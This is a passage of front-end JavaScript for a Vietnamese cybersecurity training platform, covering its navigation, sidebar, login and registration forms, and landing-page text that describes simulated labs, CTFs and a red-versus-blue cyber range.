(function () {
'use strict';
/* ---------- tiện ích ---------- */
const $ = (s, r) => (r || document).querySelector(s);
const esc = s => String(s == null ? '' : s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const L4 = ['A', 'B', 'C', 'D'];
const pct = (a, b) => b ? Math.round(a / b * 100) : 0;
function toast(m) { const t = $('#toast'); t.textContent = m; t.classList.add('show'); clearTimeout(toast.t); toast.t = setTimeout(() => t.classList.remove('show'), 2800); }
const ICONS = {
  home: '<path d="M3 10.5 12 3l9 7.5V20a1 1 0 0 1-1 1h-5v-6H9v6H4a1 1 0 0 1-1-1z"/>',
  exam: '<rect x="5" y="3" width="14" height="18" rx="2"/><path d="M9 8h6M9 12h6M9 16h3"/>',
  term: '<rect x="3" y="4" width="18" height="16" rx="2"/><path d="m7 9 3 3-3 3M13 15h4"/>',
  shield: '<path d="M12 3 4 6v6c0 5 3.4 8.3 8 9.5 4.6-1.2 8-4.5 8-9.5V6z"/><path d="M12 8v5M12 16h.01"/>',
  flag: '<path d="M5 21V4M5 4h11l-2 4 2 4H5"/>',
  trophy: '<path d="M8 4h8v5a4 4 0 0 1-8 0zM8 6H5a3 3 0 0 0 3 4M16 6h3a3 3 0 0 1-3 4M10 17h4M12 13v4M8 21h8"/>',
  chart: '<path d="M4 20V10M10 20V4M16 20v-7M22 20H2"/>',
  users: '<circle cx="9" cy="8" r="3.5"/><path d="M2.5 20c.8-3.6 3.4-5.5 6.5-5.5s5.7 1.9 6.5 5.5M16 4.6a3.5 3.5 0 0 1 0 6.8M18 14.8c1.9.8 3.1 2.5 3.5 5.2"/>',
  key: '<circle cx="8" cy="15" r="4"/><path d="m11 12 9-9M17 6l3 3M14 9l2 2"/>',
  logout: '<path d="M15 4h3a2 2 0 0 1 2 2v12a2 2 0 0 1-2 2h-3M10 16l-4-4 4-4M6 12h10"/>',
  menu: '<path d="M4 6h16M4 12h16M4 18h16"/>', x: '<path d="M6 6l12 12M18 6 6 18"/>',
  moon: '<path d="M20 14.5A8 8 0 1 1 9.5 4a6.5 6.5 0 0 0 10.5 10.5z"/>', down: '<path d="M12 4v12M6 11l6 6 6-6M5 20h14"/>',
  refresh: '<path d="M20 11a8 8 0 0 0-14.3-4.9L4 8M4 4v4h4M4 13a8 8 0 0 0 14.3 4.9L20 16M20 20v-4h-4"/>',
  plus: '<path d="M12 5v14M5 12h14"/>', copy: '<rect x="8" y="8" width="12" height="12" rx="2"/><path d="M16 8V5a1 1 0 0 0-1-1H5a1 1 0 0 0-1 1v10a1 1 0 0 0 1 1h3"/>',
  check: '<path d="m5 12 5 5 9-10"/>', alert: '<path d="M12 3 2 20h20zM12 10v4M12 17h.01"/>', clock: '<circle cx="12" cy="12" r="9"/><path d="M12 7v5l3 2"/>',
  arrow: '<path d="M5 12h14M13 6l6 6-6 6"/>', search: '<circle cx="11" cy="11" r="7"/><path d="m20 20-4-4"/>', lock: '<rect x="5" y="11" width="14" height="10" rx="2"/><path d="M8 11V7a4 4 0 0 1 8 0v4"/>',
  bell: '<path d="M6 8a6 6 0 1 1 12 0c0 7 3 9 3 9H3s3-2 3-9"/><path d="M10.3 21a1.94 1.94 0 0 0 3.4 0"/>',
  msg: '<path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z"/>',
  book: '<path d="M4 19.5A2.5 2.5 0 0 1 6.5 17H20V3H6.5A2.5 2.5 0 0 0 4 5.5z"/><path d="M4 19.5A2.5 2.5 0 0 0 6.5 22H20v-5"/>',
  play: '<rect x="2" y="5" width="20" height="14" rx="3"/><path d="m10 9 5 3-5 3z"/>',
  cards: '<rect x="3" y="6" width="14" height="14" rx="2"/><path d="M7 3h12a2 2 0 0 1 2 2v12"/>',
  map: '<circle cx="12" cy="12" r="2.5"/><circle cx="4" cy="5" r="2"/><circle cx="20" cy="5" r="2"/><circle cx="4" cy="19" r="2"/><circle cx="20" cy="19" r="2"/><path d="M10 10.5 5.5 6.3M14 10.5l4.5-4.2M10 13.5l-4.5 4.2M14 13.5l4.5 4.2"/>',
  ext: '<path d="M14 4h6v6M20 4l-9 9M18 14v5a1 1 0 0 1-1 1H5a1 1 0 0 1-1-1V7a1 1 0 0 1 1-1h5"/>',
  cls: '<path d="M2 9l10-5 10 5-10 5z"/><path d="M6 11v5c0 1.7 2.7 3 6 3s6-1.3 6-3v-5M22 9v6"/>',
  target: '<circle cx="12" cy="12" r="9"/><circle cx="12" cy="12" r="5"/><circle cx="12" cy="12" r="1"/>',
  search: '<circle cx="11" cy="11" r="6.5"/><path d="m16 16 4.5 4.5"/>',
  pin: '<path d="M9 4h6l-1 6 3 3v2H7v-2l3-3zM12 15v6"/>',
  lock: '<rect x="5" y="11" width="14" height="9" rx="1.5"/><path d="M8 11V8a4 4 0 0 1 8 0v3"/>',
  heart: '<path d="M12 20s-7-4.4-7-10a4 4 0 0 1 7-2.6A4 4 0 0 1 19 10c0 5.6-7 10-7 10z"/>',
  eye: '<path d="M2.5 12S6 5.5 12 5.5 21.5 12 21.5 12 18 18.5 12 18.5 2.5 12 2.5 12z"/><circle cx="12" cy="12" r="2.8"/>',
  reply: '<path d="M10 8 5 12.5l5 4.5M5.5 12.5H14a5 5 0 0 1 5 5V19"/>',
  image: '<rect x="3" y="4.5" width="18" height="15" rx="2"/><circle cx="8.5" cy="10" r="1.6"/><path d="m4 17 4.5-4 3.5 3 3-3L21 16"/>'
};
const BRAND = 'cyberEdu';
const logo = () => `<a class="logo" href="#/"><img src="icon.svg" alt=""><span class="logo-t"><b>cyberEdu</b><small>Nền tảng đào tạo An Toàn Thông Tin</small></span></a>`;
const ic = n => `<svg class="i" viewBox="0 0 24 24" aria-hidden="true">${ICONS[n] || ''}</svg>`;
const initials = n => { const w = String(n || '?').trim().split(/\s+/); return ((w.length > 1 ? w[w.length - 2][0] : '') + w[w.length - 1][0]).toUpperCase(); };
function ago(t) {
  if (!t) return 'Chưa bao giờ';
  const s = (Date.now() - t) / 1000;
  if (s < 90) return 'Vừa xong'; if (s < 3600) return Math.round(s / 60) + ' phút trước'; if (s < 86400) return Math.round(s / 3600) + ' giờ trước';
  if (s < 7 * 86400) return Math.round(s / 86400) + ' ngày trước';
  return new Date(t).toLocaleDateString('vi-VN');
}
const dt = t => t ? new Date(t).toLocaleString('vi-VN', { day: '2-digit', month: '2-digit', hour: '2-digit', minute: '2-digit' }) : '';
const tone = p => p == null ? '' : p >= 80 ? 'ok' : p >= 60 ? 'warn' : 'bad';
const STATUS = { ready: ['Sẵn sàng thi', 'ok'], near: ['Gần đạt', 'info'], study: ['Cần ôn thêm', 'warn'], help: ['Cần hỗ trợ', 'bad'], none: ['Chưa thi thử', ''] };
const statusPill = s => `<span class="pill ${STATUS[s][1]}">${ic({ ready: 'check', near: 'target', study: 'alert', help: 'alert', none: 'clock' }[s])}${STATUS[s][0]}</span>`;
const bar = (p, cls) => `<div class="bar ${cls == null ? tone(p) : cls}"><i style="width:${Math.max(0, Math.min(100, p || 0))}%"></i></div>`;

/* ---------- giao tiếp máy chủ ---------- */
let ME = null, MODS = [], DOMS = [];
// Phiên bản giao diện: máy chủ gửi X-App-Ver; khi đổi (vừa deploy) thì lần chuyển trang kế tiếp tải lại trang để dùng bản mới.
let APPV = '', STALE = false;
async function api(p, body) {
  const r = await fetch('api/' + p, body !== undefined ? { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body), credentials: 'same-origin' } : { credentials: 'same-origin' });
  const v = r.headers.get('X-App-Ver'); if (v) { if (!APPV) APPV = v; else if (v !== APPV) STALE = true; }
  let d = {}; try { d = await r.json(); } catch (e) { throw new Error('Không kết nối được máy chủ.'); }
  if (r.status === 401 && p !== 'login' && p !== 'me') { ME = null; D = {}; render(); throw new Error(d.error || 'Phiên đăng nhập đã hết.'); }
  if (!r.ok) throw new Error(d.error || 'Lỗi máy chủ.');
  return d;
}

/* ---------- giao diện sáng/tối ---------- */
function applyTheme() { let t = ''; try { t = localStorage.getItem('ce-theme') || ''; } catch (e) {} if (t) document.documentElement.dataset.theme = t; else delete document.documentElement.dataset.theme; }
applyTheme();

/* ---------- hạng ---------- */
const TIERS = [[0, 'Tân binh', '#7a869b'], [300, 'Trinh sát', '#a2623a'], [800, 'Phân tích viên', '#5d8fd6'], [1500, 'Phòng thủ viên', '#c58a12'], [2500, 'Vệ binh', '#12998a'], [4000, 'Kiến trúc sư phòng thủ', '#323130']];
function tierOf(x) { let i = 0; TIERS.forEach((t, k) => { if (x >= t[0]) i = k; }); return { i, name: TIERS[i][1], next: TIERS[i + 1] || null, base: TIERS[i][0] }; }
function badge(i, size) {
  const c = TIERS[i][2]; let ch = '';
  for (let k = 0; k <= i && k < 5; k++) { const y = 30 - k * 4.6; ch += `<path d="M11 ${y} L20 ${y - 5} L29 ${y}" fill="none" stroke="#fff" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/>`; }
  if (i === 5) ch = '<path d="M20 10l3 6.2 6.8.9-5 4.7 1.3 6.7L20 25.2l-6.1 3.3 1.3-6.7-5-4.7 6.8-.9z" fill="#fff"/>';
  return `<svg width="${size}" height="${size}" viewBox="0 0 40 40" role="img" aria-label="Hạng ${esc(TIERS[i][1])}"><path d="M20 2l15 5v12c0 9.5-6.3 16-15 19C11.3 35 5 28.5 5 19V7z" fill="${c}"/>${ch}</svg>`;
}

/* ---------- điều hướng ---------- */
/* Không gian học tập = LỚP. Học viên chọn lớp (nếu thuộc nhiều lớp); menu gồm 3 nhóm:
   Lớp học (tài liệu, thảo luận, xếp hạng của lớp) · Luyện tập (theo loại khóa) · Mở rộng (tính năng chung). */
const NAV_DEFENSE = [['tong-quan', 'Bảng luyện thi', 'chart'], ['lo-trinh', 'Lộ trình học', 'map'], ['video', 'Video bài giảng', 'play'], ['flashcard', 'Flashcard', 'cards'], ['thi-thu', 'Thi thử', 'exam'], ['lab', 'Lab terminal', 'term'], ['tinh-huong', 'Tình huống', 'shield'], ['ctf', 'CTF', 'flag']];
let COURSE = '', CLASSNOW = ''; try { COURSE = localStorage.getItem('th-course') || ''; CLASSNOW = localStorage.getItem('th-class') || ''; } catch (e) {}
function curCourse() {
  const cs = (ME && ME.courses) || [];
  if (ME && ME.role !== 'admin') { const k = (ME.classes || []).find(x => x.id === CLASSNOW); if (k && cs.some(c => c.id === k.courseId)) COURSE = k.courseId; }
  const c = cs.find(x => x.id === COURSE) || cs[0] || null; if (c) COURSE = c.id; return c;
}
function curClass() { const c = curCourse(); if (!c || !ME || ME.role === 'admin') return null; const ks = (ME.classes || []).filter(x => x.courseId === c.id); return ks.find(x => x.id === CLASSNOW) || ks[0] || null; }
function setCourse(id) { COURSE = id; try { localStorage.setItem('th-course', id); } catch (e) {} delete D.board; }
function setClass(id) { const k = (ME.classes || []).find(x => x.id === id); if (!k) return; CLASSNOW = id; try { localStorage.setItem('th-class', id); } catch (e) {} setCourse(k.courseId); }
const hasExtra = c => !!c && (c.kind === 'defense' || c.id === 'ethical-hacking');
function navFor() {
  const c = curCourse(), k = c ? c.kind : '', adm = ME && ME.role === 'admin';
  const cls = [['gioi-thieu', 'Trang lớp', 'home'], ['bai-tap', 'Bài tập', 'exam'], ['tai-lieu', 'Tài liệu', 'doc'], ['thao-luan', 'Thảo luận', 'msg'], ['xep-hang', 'Xếp hạng', 'trophy']];
  const prac = !c ? [] : k === 'defense' ? (adm ? NAV_DEFENSE.slice(1) : NAV_DEFENSE) : k === 'ctf' ? [['ctf', 'CTF', 'flag']] : [...(rmOf(c) ? [['lo-trinh', 'Lộ trình học', 'map']] : []), ...(QZ.has(c.id) ? [['thi-thu', 'Thi thử', 'exam']] : []), ...(FCC[c.id] ? [['flashcard', 'Flashcard', 'cards']] : []), ...(hasExtra(c) ? [['lab', 'Lab terminal', 'term']] : []), ...(CTFC.has(c.id) ? [['ctf', 'CTF', 'flag']] : []), ...(c.id === 'ethical-hacking' ? [['live-demo', 'Live demo', 'flask']] : []), ['video', 'Video bài giảng', 'play']];
  // Nhóm Mở rộng (kèm Đấu trường (Cyber Range), xem extLinks) dùng chung cho hai khóa có sẵn.
  const extra = hasExtra(c) ? [['prompt-ai', 'Prompt Challenge', 'msg'], ['an-toan-mobile', 'An toàn thiết bị di động', 'phone']] : [];
  if (adm) return [['Quản lý', [['lop', 'Tình hình lớp', 'chart'], ['hoc-vien', 'Học viên', 'users'], ['lop-hoc', 'Lớp học', 'cls'], ['khoa-hoc', 'Khóa học', 'book']]], ['Nội dung lớp', cls], ['Luyện tập', prac], ['Mở rộng', extra], ['Cấu hình hệ thống', [['trang-chu', 'Cấu hình homepage', 'home'], ['tai-khoan', 'Tài khoản', 'key']]]];
  if (!c) return [['Khóa học', [['khoa-cua-toi', 'Khóa học', 'book']]]];
  return [['Khóa học', [['khoa-cua-toi', 'Tất cả khóa học', 'book']]], ['Nội dung lớp', cls], ['Luyện tập', prac]].concat(extra.length ? [['Mở rộng', extra]] : []);
}
let route = '', arg = '', query = new URLSearchParams(), navOpen = false, MODAL = '';
function readRoute() {
  const h = location.hash.replace(/^#\/?/, ''), [p, q] = h.split('?'), parts = p.split('/');
  const nav = navFor(), ok = nav.some(g => g[1].some(x => x[0] === parts[0])) || (parts[0] === 'khoa-cua-toi' && ME && ME.role !== 'admin');
  route = ok ? parts[0] : (ME && ME.role === 'admin' ? 'lop' : (nav[0][1][0] || ['khoa-cua-toi'])[0]); arg = ok ? parts[1] || '' : ''; query = new URLSearchParams(q || '');
}
window.addEventListener('hashchange', () => { if (STALE && !(FL.phase === 'play' || X.phase === 'run')) { location.reload(); return; } if (/^#\/?thao-luan/.test(location.hash)) { FO.tid = ''; FO.listKey = ''; } if (!ME) { regErr = loginErr = ''; render(); window.scrollTo(0, 0); return; } readRoute(); navOpen = false; MODAL = ''; if (NOTIF.open) { NOTIF.open = false; paintBell(); } render(); window.scrollTo(0, 0); });

/* ---------- dữ liệu ---------- */
let D = {}; // ov, ctf, board, sum, stu:{}
const loading = {};
function need(key, fn) {
  if (D[key] !== undefined) return true;
  if (!loading[key]) { loading[key] = fn().then(v => { D[key] = v; }).catch(e => { D[key] = null; toast(e.message); }).finally(() => { delete loading[key]; render(); }); }
  return false;
}
const loadOv = () => api('overview'), loadLab = () => api('lab');
function refreshOv() { api('overview').then(v => { D.ov = v; render(); }).catch(() => {}); }
const skeleton = t => `<div class="page"><div class="page-head"><h1>${esc(t)}</h1></div><div class="card empty">Đang tải dữ liệu…</div></div>`;

/* ---------- khung ---------- */
function render() {
  const root = $('#root');
  if (!ME) { const h = location.hash, reg = /^#\/?dang-ky/.test(h), lg = !reg && (!/^#?\/?$/.test(h) || !!loginErr);
    document.title = reg ? 'Đăng ký · ' + BRAND : lg ? 'Đăng nhập · ' + BRAND : BRAND;
    if (!reg && !lg) { root.innerHTML = vLanding(); return; }
    root.innerHTML = reg ? vRegister() : vLogin(); const u = $(reg ? '#rg-code' : '#lg-u'); if (u && !u.value) u.focus(); return; }
  document.title = BRAND;
  if (ME.mustChange) { root.innerHTML = vForceChange(); return; }
  readRoute(); hideTip();
  const active = document.activeElement && document.activeElement.id;
  const body = (VIEWS[route] || VIEWS['tong-quan'])();
  root.innerHTML = `<div class="shell ${navOpen ? 'open' : ''} ${(route === 'thi-thu' && X.phase === 'run') || (route === 'flashcard' && FL.phase !== 'setup') ? 'focus' : ''}">${sidebar()}<div class="scrim" data-act="navclose"></div>
    <div class="main"><header class="topbar"><button class="icon-btn" data-act="navopen" aria-label="Mở menu">${ic('menu')}</button>${logo()}<span style="margin-left:auto">${bellBtn()}</span></header>${body}</div></div>
    ${MODAL ? `<div class="modal" data-act="modalbg"><div class="modal-box ${MODAL.wide ? 'wide' : ''}" role="dialog" aria-modal="true">${MODAL.html}</div></div>` : ''}`;
  if (route === 'lab') { const o = $('.term-out'); if (o) o.scrollTop = o.scrollHeight; }
  if (route === 'prompt-ai') prLive();
  if (route === 'thao-luan') foAfter();
  if (active === 'term-in' || active === 'hv-q' || active === 'ac-q' || active === 'asg-q' || active === 'fo-q') { const el = $('#' + active); if (el) { el.focus(); const v = el.value; el.value = ''; el.value = v; } }
  tick();
}
// Ô "không gian học tập": học viên chọn lớp (gộp theo khóa); giảng viên chọn khóa.
function spaceBox(crs, cs) {
  if (ME.role === 'admin') return cs.length > 1 ? `<label class="crs"><span>Khóa học</span><select data-chg="course" aria-label="Chọn khóa học">${cs.map(c => `<option value="${c.id}" ${crs && crs.id === c.id ? 'selected' : ''}>${esc(c.name)}</option>`).join('')}</select></label>` : crs ? `<div class="crs"><span>Khóa học</span><strong>${esc(crs.name)}</strong></div>` : '';
  const ks = (ME.classes || []).filter(k => cs.some(c => c.id === k.courseId)), cur = curClass(), cn = id => (cs.find(c => c.id === id) || {}).name || '';
  if (!ks.length) return '';
  const join = `<a class="crs-join" href="#/khoa-cua-toi">${ic('plus')}Khóa học khác</a>`;
  if (ks.length === 1) return `<div class="crs space"><span>Lớp của bạn</span><strong>${esc(ks[0].name)}</strong><em>${esc(cn(ks[0].courseId))}</em>${join}</div>`;
  return `<label class="crs space"><span>Lớp của bạn</span><select data-chg="space" aria-label="Chọn lớp học">${cs.filter(c => ks.some(k => k.courseId === c.id)).map(c => `<optgroup label="${esc(c.name)}">${ks.filter(k => k.courseId === c.id).map(k => `<option value="${k.id}" ${cur && cur.id === k.id ? 'selected' : ''}>${esc(k.name)}</option>`).join('')}</optgroup>`).join('')}</select><em>${esc(crs ? crs.name : '')}</em>${join}</label>`;
}
function extLinks() {
  if (!ME.challenge) return '';
  if (!hasExtra(curCourse())) return '';
  return `<a href="#" data-act="challenge" title="Hai đội tấn công và phòng thủ trên hệ thống mô phỏng (mở tab mới)">${ic('flag')}<span>Đấu trường (Cyber Range)</span></a>`;
}
function sidebar() {
  const nav = navFor(), ov = D.ov, t = ov && ov.totals, crs = curCourse(), cs = ME.courses || [];
  if (ME.role !== 'admin' && hasExtra(crs)) need('labp', loadLab);
  const cnt = { 'lo-trinh': ov && ME.role !== 'admin' ? `${(ov.progress.learned || []).length}/20` : '', lab: D.labp ? `${D.labp.lab.length}/${D.labp.total}` : '', 'tinh-huong': ov ? `${ov.progress.scn.length}/${t.scn}` : '', ctf: ov ? `${ov.progress.ctf.length}/${t.ctf}` : '' };
  if (crs && crs.kind !== 'defense' && rmOf(crs)) { const r = ME.role !== 'admin' && need(rmKey(crs.id), loadRm(crs.id)) && D[rmKey(crs.id)]; cnt['lo-trinh'] = r ? `${r.learned.length}/${Object.keys(rmOf(crs).modules).length}` : ''; }
  if (crs && CTFC.has(crs.id)) { const x = ME.role !== 'admin' && D[ctfKey(crs.id)]; cnt.ctf = x ? `${x.items.filter(i => i.solved).length}/${x.items.length}` : ''; }
  if (ME.role === 'admin' || (crs && crs.kind === 'ctf')) { cnt.lab = cnt['tinh-huong'] = cnt.ctf = ''; if (D.sum) cnt['hoc-vien'] = String(D.sum.totals.students); }
  const xp = ov ? ov.stats.xp.total : 0, tr = tierOf(xp);
  // Học viên: ở trang danh sách khóa chỉ hiện nhóm "Khóa học"; vào một khóa mới hiện menu chi tiết + ô chọn lớp.
  const student = ME.role !== 'admin', inCatalog = student && (route === 'khoa-cua-toi' || !crs);
  const groups = inCatalog ? nav.filter(g => g[1].some(x => x[0] === 'khoa-cua-toi')) : nav;
  return `<aside class="side" aria-label="Điều hướng">
    <div class="side-top">${logo()}${bellBtn()}</div>
    ${inCatalog ? '' : spaceBox(crs, cs)}
    ${groups.map(g => { const ext = g[0] === 'Mở rộng' ? extLinks() : ''; if (!g[1].length && !ext) return ''; return `<nav class="nav-group" aria-label="${esc(g[0])}"><div class="nav-label">${esc(g[0])}</div>${g[1].map(x => `<a href="#/${x[0]}" ${x[0] === route ? 'aria-current="page"' : ''}>${ic(x[2])}<span>${x[1]}</span>${cnt[x[0]] ? `<span class="cnt num">${cnt[x[0]]}</span>` : ''}</a>`).join('')}${ext}</nav>`; }).join('')}
    <div class="side-user">
      <div class="who"><span class="avatar">${esc(initials(ME.name))}</span><div class="who-t"><strong>${esc(ME.name)}</strong><span>${ME.role === 'admin' ? 'Giảng viên' : crs && crs.kind === 'defense' ? `${esc(tr.name)} · <span class="num">${xp} XP</span>` : 'Học viên'}</span></div></div>
      <div class="side-actions"><button class="ico" data-act="pwopen" title="Đổi mật khẩu" aria-label="Đổi mật khẩu">${ic('key')}</button><button class="ico" data-act="theme" title="Giao diện sáng/tối" aria-label="Đổi giao diện sáng tối">${ic('moon')}</button><button data-act="logout">${ic('logout')}Đăng xuất</button></div>
    </div></aside>`;
}

/* ---------- Trang chủ (nội dung do admin cấu hình, khối an toàn, text luôn escape) ---------- */
let HOMEC = null, homeLoading = false;
const HOME_DEF = { blocks: [
  { type: 'hero', on: true, title: 'Học An toàn thông tin bằng thực hành', lead: 'Hai khóa Ethical Hacking và Proactive Defense: thi thử theo module, gõ lệnh trên mạng giả lập, giải tình huống và CTF. Giảng viên theo dõi tiến độ từng học viên.' },
  { type: 'features', on: true, items: [
    { icon: 'exam', title: 'Thi thử có chấm điểm', text: 'Đề ngẫu nhiên, tính giờ, giải thích từng câu, thống kê theo module.' },
    { icon: 'term', title: 'Lab terminal', text: 'nmap, ss, ufw, grep trên mạng 10.0.10.0/24 giả lập.' },
    { icon: 'flag', title: 'Tình huống và CTF', text: 'Viết luật firewall, đọc log, phân tích gói tin, tìm flag.' }
  ] },
  { type: 'note', on: true, text: 'Câu hỏi dùng để tự luyện, không phải đề thi của bất kỳ chứng chỉ nào.' }
] };
function loadHome() { if (HOMEC || homeLoading) return; homeLoading = true; fetch('api/home', { credentials: 'same-origin' }).then(r => r.json()).then(h => { HOMEC = (h && Array.isArray(h.blocks) && h.blocks.length) ? h : HOME_DEF; homeLoading = false; if (!ME) render(); }).catch(() => { homeLoading = false; HOMEC = HOME_DEF; }); }
const homeHref = s => { s = String(s || ''); return (/^#\//.test(s) || /^https:\/\//.test(s)) ? s : '#/dang-ky'; };
function homeBlock(b) {
  if (b.on === false) return '';
  if (b.type === 'hero') return `<div class="stack loose"><h1>${esc(b.title || '')}</h1>${b.lead ? `<p class="lead">${esc(b.lead)}</p>` : ''}</div>`;
  if (b.type === 'features') return `<div class="feat">${(b.items || []).map(it => `<div><span class="fi">${ic(it.icon || 'check')}</span><p><strong>${esc(it.title || '')}</strong><span>${esc(it.text || '')}</span></p></div>`).join('')}</div>`;
  if (b.type === 'note') return `<p class="foot small muted">${esc(b.text || '')}</p>`;
  if (b.type === 'stats') return `<div class="home-stats">${(b.items || []).map(it => `<div><strong class="num">${esc(it.num || '')}</strong><span>${esc(it.label || '')}</span></div>`).join('')}</div>`;
  if (b.type === 'cta') return `<p class="home-cta"><a class="btn" href="${esc(homeHref(b.href))}">${esc(b.label || 'Bắt đầu')}</a>${b.text ? `<span class="muted small">${esc(b.text)}</span>` : ''}</p>`;
  return '';
}
function homeHero() { loadHome(); const h = (HOMEC && Array.isArray(HOMEC.blocks) && HOMEC.blocks.length) ? HOMEC : HOME_DEF; return `<section class="auth-hero">${logo()}${(h.blocks || []).map(homeBlock).join('')}</section>`; }
/* ---------- đăng nhập ---------- */
let loginErr = '';
function vLogin() {
  return `<div class="auth">
   ${homeHero()}
   <main class="auth-main"><div class="auth-card">
    <div class="stack tight"><h1>Đăng nhập</h1><p class="muted">Dùng tài khoản do giảng viên cấp cho bạn.</p></div>
    ${loginErr ? `<div class="err" role="alert">${esc(loginErr)}</div>` : ''}
    <form data-form="login" novalidate>
     <label class="field" for="lg-u">Tên đăng nhập<input type="text" id="lg-u" name="username" autocomplete="username" autocapitalize="off" spellcheck="false" required></label>
     <label class="field" for="lg-p">Mật khẩu<input type="password" id="lg-p" name="password" autocomplete="current-password" required></label>
     <label class="row small muted" style="gap:8px;font-weight:500"><input type="checkbox" data-act="showpw"> Hiện mật khẩu</label>
     <button class="btn" type="submit">Đăng nhập</button>
    </form>
    <p class="small muted">Chưa có tài khoản? <a href="#/dang-ky">Đăng ký bằng mã lớp</a></p>
    <p class="small muted">Quên mật khẩu? Nhờ giảng viên đặt lại.</p>
   </div></main></div>`;
}
let regErr = '', regVals = {};
function vRegister() {
  const v = k => esc(regVals[k] || '');
  return `<div class="auth"><section class="auth-hero">${logo()}
    <div class="stack loose"><h1>Tham gia lớp học</h1><p class="lead">Nhập mã lớp giảng viên đưa cho bạn. Mã đúng thì tài khoản được xếp vào lớp đang mở và bạn vào học ngay.</p></div><span></span></section>
   <main class="auth-main"><div class="auth-card"><div class="stack tight"><h1>Đăng ký</h1><p class="muted">Đã có tài khoản? <a href="#/dang-nhap">Đăng nhập</a></p></div>
    ${regErr ? `<div class="err" role="alert">${esc(regErr)}</div>` : ''}
    <form data-form="register" novalidate>
     <label class="field" for="rg-code">Mã lớp<span class="hint">Phân biệt chữ hoa, chữ thường; chữ O khác số 0.</span><input type="text" id="rg-code" value="${v('code')}" autocomplete="off" autocapitalize="off" spellcheck="false" required></label>
     <label class="field" for="rg-name">Họ tên<input type="text" id="rg-name" value="${v('name')}" maxlength="60" autocomplete="name" required></label>
     <label class="field" for="rg-u">Tên đăng nhập<span class="hint">a-z, 0-9, dấu . _ -, ví dụ an.nguyen</span><input type="text" id="rg-u" value="${v('username')}" autocomplete="username" autocapitalize="off" spellcheck="false" required></label>
     <label class="field" for="rg-p">Mật khẩu<span class="hint">Ít nhất 8 ký tự</span><input type="password" id="rg-p" autocomplete="new-password" required></label>
     <label class="field" for="rg-r">Nhập lại mật khẩu<input type="password" id="rg-r" autocomplete="new-password" required></label>
     <button class="btn" type="submit">Tạo tài khoản và vào học</button>
    </form></div></main></div>`;
}
/* ---------- trang giới thiệu (chưa đăng nhập) ---------- */
// Hai khóa học (Ethical Hacking, Proactive Defense) và Đấu trường (Cyber Range). Admin sửa được ở "Cấu hình homepage".
const LP_PROGS = [
  { ic: 'target', name: 'Ethical Hacking', lead: 'Tấn công có đạo đức', d: 'Hiểu cách kẻ tấn công trinh sát, quét và khai thác hệ thống để kiểm thử đúng phạm vi được phép. Học theo 21 module, từ nhập môn tới an ninh AI.', tags: ['500 câu hỏi', '250 flashcard', '24 nhiệm vụ lab', '36 CTF'], foot: 'Khóa học 1' },
  { ic: 'shield', name: 'Proactive Defense', lead: 'Phòng thủ chủ động', d: 'Bảo vệ, phát hiện, ứng phó và dự đoán: dựng lớp phòng thủ, đọc log, săn tìm dấu hiệu tấn công và xử lý sự cố qua 20 module.', tags: ['410 câu hỏi', '24 nhiệm vụ lab', '6 tình huống', '15 CTF'], foot: 'Khóa học 2' },
  { ic: 'trophy', name: 'Đấu trường (Cyber Range)', lead: 'Red Team đối đầu Blue Team', d: 'Giải đấu tấn công, phòng thủ theo đội trên hệ thống mô phỏng: DoS, dò mật khẩu SSH, phishing và ransomware. Không chạm tới mạng thật.', tags: ['4 kịch bản', 'Ghép đội tự động', 'Xếp hạng trực tiếp'], foot: 'Chung cho cả hai khóa' }
];
const LP_FEAT = [
  ['map', 'Lộ trình rõ ràng', 'Biết nên học gì trước, gì sau. Mỗi module có sơ đồ ý, điểm cần nhớ và tài liệu đọc thêm.', 'Từ nhập môn tới chuyên sâu'],
  ['term', 'Thực hành mô phỏng', 'Gõ lệnh trong terminal giả lập ngay trên trình duyệt, không cần cài máy ảo và không đụng hệ thống thật.', 'Làm được mới là học xong'],
  ['exam', 'Thi thử có giải thích', 'Đề ngẫu nhiên, tính giờ, giải thích từng câu và chỉ ra module bạn còn yếu.', 'Máy chủ chấm điểm'],
  ['cards', 'Flashcard', 'Ôn kiến thức bằng thẻ ghi nhớ, tự quay lại những thẻ bạn chưa thuộc.', 'Ôn mọi lúc'],
  ['msg', 'Thảo luận theo lớp', 'Đặt câu hỏi, bình luận ngay trên bài giảng và tài liệu. Giảng viên nhận thông báo và trả lời.', 'Học cùng nhau'],
  ['trophy', 'Xếp hạng theo lớp', 'Mỗi lớp có bảng xếp hạng riêng để thấy mình tiến bộ qua từng tuần.', 'Động lực học đều']
];
const LP_FAQ = [
  ['cyberEdu là gì?', 'Nền tảng mã nguồn mở để đào tạo An toàn thông tin, gồm phần học tập và phần thực hành mô phỏng Đấu trường (Cyber Range). Trường học, tổ chức và cộng đồng có thể tự cài đặt và tùy biến.'],
  ['Có những khóa học nào?', 'Hai khóa có sẵn: Ethical Hacking (tấn công có đạo đức) và Proactive Defense (phòng thủ chủ động). Giảng viên có thể tạo thêm khóa video và tải tài liệu của mình lên.'],
  ['Làm sao để có tài khoản?', 'Xin mã lớp từ giảng viên rồi vào trang Đăng ký. Mã đúng thì tài khoản được tạo ngay và bạn được ghi danh vào khóa học của lớp đó.'],
  ['Thực hành có tấn công hệ thống thật không?', 'Không. Terminal, log và mạng trong bài đều là mô phỏng. Chỉ áp dụng kỹ thuật đã học lên hệ thống mà bạn được phép kiểm thử.'],
  ['Ai xem được kết quả học của tôi?', 'Giảng viên xem được tiến độ để hỗ trợ bạn. Bảng xếp hạng chỉ hiện với học viên cùng lớp.'],
  ['Quên mật khẩu thì sao?', 'Nhờ giảng viên đặt lại. Bạn sẽ đặt mật khẩu mới ở lần đăng nhập kế tiếp.']
];
function lpPreview() {
  const cs = [['target', 'Ethical Hacking', 'Trinh sát và quét mạng', 6, 21], ['shield', 'Proactive Defense', 'Lab phân tích log SSH', 14, 24], ['trophy', 'Đấu trường (Cyber Range)', 'Red Team và Blue Team', 2, 4]];
  return `<div class="lp-win" aria-hidden="true">
    <div class="lp-win-bar"><i></i><i></i><i></i><span>cyberEdu</span></div>
    <div class="lp-win-body">
     <div class="lp-mini">
      <span class="lp-mini-k">Khóa học của tôi</span>
